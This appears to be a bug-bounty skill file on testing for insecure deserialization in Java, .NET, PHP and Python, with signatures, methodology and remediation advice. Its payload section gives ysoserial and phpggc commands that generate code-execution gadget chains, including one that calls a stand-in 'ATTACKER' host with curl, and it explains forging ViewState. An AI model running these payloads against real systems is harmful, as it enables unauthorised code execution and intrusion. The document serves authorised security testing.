---
name: bb-deserialization
description: "Serialized data: Java/.NET/PHP/Python/Ruby gadget chains and payloads."
---

# Deserialization — Bug Bounty Skill

## Overview

Deserialization is dangerous for one specific reason: **the payload picks the type**. When a formatter
reads the concrete class to instantiate *from the serialized data* rather than from the declared target,
the attacker chooses which object gets constructed. That constructed object's property setters,
deserialization callbacks, or type converters run as a side effect — and a gadget chain of such side
effects reaches a command, a process start, or a file operation.

The fix is almost always to stop resolving types from the data. You find these by locating every
formatter that honours an embedded or annotated type, then asking whether untrusted bytes reach it.

**The distinction that separates a finding from a false positive: type resolution.** A formatter that
deserializes to a *fixed, known* type with no type resolution is not injectable. Name the
type-resolving sinks first and ignore the rest.

### Signatures — what to look for in traffic

| Format | Signature |
|---|---|
| Java binary | starts `0xACED0005` (hex), or `rO0AB` in Base64 |
| Java gzip+Base64 | starts `H4sIAAAAAAAA` |
| PHP | `O:4:"User":2:{s:4:"name";s:5:"admin";…}` or `a:2:{i:0;s:5:"hello";…}` |
| .NET ViewState | `__VIEWSTATE` parameter, Base64 starting `/wEP` |
| Python pickle | binary starting `0x80` (protocol version) |

```bash
# search the proxy history for serialized signatures
# Burp: Proxy > HTTP History > Search > "rO0AB"
echo "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA..." | base64 -d | xxd | head
```

### Where it appears per platform

- **.NET** — `BinaryFormatter`, `SoapFormatter`, `NetDataContractSerializer`, `LosFormatter` and
  `ObjectStateFormatter` behind ViewState, and JSON/XML serializers configured with **type-name
  handling** or a permissive binder. ViewState is the classic source when the machine key is weak or
  absent, letting an attacker forge a valid signed payload.
- **Java** — `ObjectInputStream` reading an untrusted stream, and the gadget-chain libraries
  (`ysoserial` chains) present on the classpath via CommonsCollections, Spring, Groovy, and similar.
- **PHP** — `unserialize()` on user input, exploited through `__wakeup`, `__destruct` and
  `__toString` magic methods (POP chains).
- **Python** — `pickle.loads`, unsafe `yaml.load`, `marshal`, `jsonpickle`, `dill`, and any numpy or
  pandas loader that unpickles. `__reduce__` or a YAML tag runs a callable during load.
- **Node** — `node-serialize`'s `_$$ND_FUNC$$_` function injection, and prototype-based RCE.

## Techniques & Methodology

### 1. Establish the type-resolving sinks first

Inventory every formatter that reads the type from the data:

- `BinaryFormatter`, `SoapFormatter`, `NetDataContractSerializer`, `LosFormatter`,
  `ObjectStateFormatter` (ViewState).
- Any JSON or XML serializer with type-name handling / a permissive binder enabled.
- `unserialize()` (PHP), `pickle.loads` / `yaml.load` (Python), `ObjectInputStream` (Java).

A serializer bound to a fixed contract with type resolution off cannot be injected — that is your
false-positive killer.

### 2. Trace untrusted bytes into each sink

Follow request bodies, ViewState fields, cookies, headers, message-queue payloads, and cache values
into the formatter. Then check the source-boundary question honestly: is the data only ever produced
internally, or can you influence it?

For .NET ViewState specifically, determine the **machine key posture**. A weak, shared, or absent key
makes the ViewState signature forgeable, which is what turns a "signed, therefore trusted" object into
attacker-controlled input.

### 3. Locate a reachable gadget

A usable gadget is a type on the *loaded* assemblies whose construction path — a property setter, an
`OnDeserialized` callback, a type converter, or an object returned into a dangerous API — performs a
side effect you can steer.

Two important corrections to intuition:

- **The gadget is usually in a referenced assembly, not your code.** It lives in framework or library
  code, so auditing only application types misses it.
- **A denylist binder ages badly.** Blocking known gadget types is bypassed by the next one; only an
  allowlist of expected types holds.

For PHP, the gadget chain is built from `__wakeup`/`__destruct`/`__toString` methods across the
loaded classes; for Java, from the classpath libraries. Match the present assemblies against known
chains rather than assuming any type resolution is exploitable.

### 4. Test without causing damage

A confirming payload constructs an attacker-chosen type and can run code, so treat every proof as a
live intrusion inside the authorized scope, on non-production infrastructure. The right confirmation is
a **benign in-scope payload** that constructs a marker type or triggers an **out-of-band callback** —
proving the formatter honours your type — rather than a destructive gadget.

### 5. Check the defences that actually stop it

- The formatter replaced with one that deserializes to a **fixed contract**.
- **Type-name handling disabled**.
- A **strict allowlist binder** (not a denylist).
- A **strong, secret machine key** for ViewState.
- For Python: an unpickler allowlist, or a verified signature on the blob.

A **post-deserialization type check does not stop it** — construction and its callbacks have already
run by the time your check executes. Say so when writing the remediation.

## Payload / Script Library

Signature detection:

```
Java binary:      0xACED0005
Java Base64:      rO0AB
Java gzip+Base64: H4sIAAAAAAAA
.NET ViewState:   /wEP   (Base64, in the __VIEWSTATE parameter)
Python pickle:    0x80   (protocol version byte)
```

```bash
# scan a proxy history for Java serialization markers
grep -rE "rO0AB|H4sIAAAAAAAA" ./proxy_history
# decode and inspect
echo "<BASE64_BLOB>" | base64 -d | xxd | head
```

PHP serialized shapes to look for in cookies, parameters, and hidden fields:

```
O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:4:"user";}
a:2:{i:0;s:5:"hello";i:1;s:5:"world";}
```

Python pickle in a cookie or API parameter: Base64-decode and check for the `0x80` protocol byte.

**The companion to `uint32` in a pickle header is `GLOBAL`.** A pickle's dangerous instructions are the
ones that reference a module by name — `pickletools` disassembles a blob and shows them:

```python
import pickletools
pickletools.dis(payload)      # look for GLOBAL referencing os, subprocess, builtins
```

If a blob's `GLOBAL` opcodes never name a dangerous module, the data is probably inert — a useful
negative test before assuming a pickle is exploitable.

**Java: confirm before you exploit.** `URLDNS` is the chain that proves the deserialization works
*without* running code — it only triggers a DNS lookup, which is exactly what you want for a safe first
confirmation:

```bash
java -jar ysoserial.jar URLDNS "http://TOKEN.collaborator.tld"
```

Only after the DNS callback confirms a working sink should you move to a code-execution chain:

```bash
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER/pwned" > payload.bin
java -jar ysoserial.jar CommonsCollections1 "id" | base64 -w0     # for HTTP transport
```

**PHP: generate the POP chain rather than assembling it.** `phpggc` carries chains for the common
frameworks, which saves hand-building them from the loaded classes' magic methods:

```bash
phpggc -l                              # list every available chain
phpggc Laravel/RCE1 system id          # a framework chain
phpggc -p phar -o exploit.phar         # a phar polyglot that triggers on file operations
```

Chains worth looking for by name: `Laravel/RCE1-10`, `Symfony/RCE1-4`, `Guzzle/RCE1`, `Monolog/RCE1-2`,
`WordPress/RCE1`, `Slim/RCE1` — all only usable if the corresponding library is loaded at a vulnerable
version.

## Tools

- **ysoserial / ysoserial.net** — gadget-chain generation for Java and .NET, once you have confirmed
  the libraries present.
- **PHPGGC** — PHP `unserialize` gadget-chain generator for common frameworks.
- **Burp Suite** — search the proxy history for serialization signatures; the **Java Deserialization
  Scanner** extension identifies `ObjectInputStream` sinks.
- **ViewState decoders** (e.g. Burp's ViewState tools, `viewgen`) — inspect and, where the key is
  weak, forge `__VIEWSTATE`.
- **`xxd` / `base64`** — inspect raw blobs to identify the format and protocol version.
- **A classpath/assembly inventory** — you cannot pick a gadget without knowing what is loaded; this is
  the step that turns "deserialization exists" into an exploit.
- **An OOB listener** — the safe confirmation channel for a marker payload.

## Testing Checklist

- [ ] Search all traffic (history, archives) for serialization signatures in every encoding.
- [ ] Enumerate every formatter/serializer the application uses.
- [ ] For each, determine whether it resolves the type from the data.
- [ ] Trace untrusted input (body, ViewState, cookie, header, queue, cache, uploaded file) to each sink.
- [ ] For ViewState, determine the machine-key strength and whether forging is feasible.
- [ ] Inventory loaded libraries/assemblies for known gadget types.
- [ ] For PHP, enumerate `__wakeup`/`__destruct`/`__toString` chains in loaded classes.
- [ ] For Python, test `pickle`/`yaml.load` surfaces including model and dataframe files.
- [ ] Confirm with a benign marker or OOB callback, never a destructive gadget.
- [ ] Check whether the fix is a fixed-contract formatter, an allowlist binder, or a strong key.
- [ ] Note explicitly that a post-deserialization type check does not remediate the issue.

## Notes & Edge Cases

- **"We deserialize to a specific class" is not a defence.** Binary, SOAP, and type-name-handling
  formatters read the type from the data regardless of the declared target. Check the *formatter*, not
  the variable's declared type.
- **Type-name handling is a footgun setting.** Enabling it on a JSON serializer for polymorphism
  reintroduces arbitrary type construction unless a strict binder constrains it.
- **"ViewState is signed" only holds if the machine key is strong and secret.** A weak or shared key
  makes the signature forgeable, and the payload becomes attacker-controlled.
- **A denylist of dangerous types is bypassed by the next gadget.** Only an allowlist of expected types
  is durable. Report the distinction.
- **A post-deserialization type check is not a fix.** Construction already ran; the side effect has
  already happened.
- **The gadget lives in a dependency.** Do not conclude "our code is safe" from reading application
  classes only — confirm the loaded library versions.
- **Model, checkpoint and dataframe files are deserialization inputs.** A pickle-based model pulled
  from a shared bucket or untrusted registry is attacker-influenced the moment its provenance is not
  controlled.
- **Treat every confirmation as a live intrusion.** Use a marker or an OOB callback; a destructive
  gadget on production is out of scope regardless of authorisation for the finding.
- **Severity is rarely in dispute here when confirmed** — unauthenticated deserialization RCE is
  critical. The dispute is usually about *reachability*, so document the full source-to-sink path.
